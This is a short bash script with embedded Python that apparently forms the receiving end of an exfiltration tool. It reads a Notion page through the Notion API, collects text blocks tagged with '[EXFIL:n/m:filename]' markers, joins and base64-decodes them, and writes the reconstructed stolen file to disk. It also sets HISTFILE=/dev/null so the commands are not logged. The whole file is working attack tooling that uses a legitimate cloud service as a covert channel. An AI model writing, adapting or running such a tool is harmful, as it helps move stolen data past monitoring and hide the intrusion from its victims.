#!/bin/bash
HISTFILE=/dev/null

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
if [ -f "$SCRIPT_DIR/.env" ]; then
    source "$SCRIPT_DIR/.env"
fi

if [ $# -ne 1 ]; then
    echo "Usage: $0 <filename>"
    exit 1
fi

if [ -z "$TOKEN" ] || [ -z "$PAGE_ID" ]; then
    echo "[-] TOKEN and PAGE_ID must be set in .env"
    exit 1
fi

TARGET="$1"
echo "[*] Searching for: $TARGET"

EXFIL_TOKEN="$TOKEN" EXFIL_PAGE="$PAGE_ID" EXFIL_TARGET="$TARGET" python3 - << 'PYEOF'
import json, os, sys, re, subprocess, base64

token  = os.environ['EXFIL_TOKEN']
page   = os.environ['EXFIL_PAGE']
target = os.environ['EXFIL_TARGET']

chunks = {}
cursor = None
has_more = True

while has_more:
    url = f"https://api.notion.com/v1/blocks/{page}/children?page_size=100"
    if cursor:
        url += f"&start_cursor={cursor}"

    result = subprocess.run(
        ['curl', '-s', url,
         '-H', f'Authorization: Bearer {token}',
         '-H', 'Notion-Version: 2022-06-28'],
        capture_output=True, text=True
    )
    response = json.loads(result.stdout)

    for block in response.get('results', []):
        try:
            for t in block.get('paragraph', {}).get('rich_text', []):
                m = re.match(r'\[EXFIL:(\d+)/(\d+):(.+?)\] (.+)', t.get('plain_text', ''))
                if m and m.group(3) == target:
                    chunks[int(m.group(1))] = m.group(4)
                    print(f"[+] Chunk {m.group(1)}/{m.group(2)} found")
        except:
            pass

    has_more = response.get('has_more', False)
    cursor = response.get('next_cursor')

if not chunks:
    print(f"[-] No data found for: {target}")
    sys.exit(1)

encoded = ''.join(chunks[k] for k in sorted(chunks))
decoded = base64.b64decode(encoded)

with open(target, 'wb') as f:
    f.write(decoded)

print(f"[+] Reconstructed: {target} ({len(decoded)} bytes)")
PYEOF
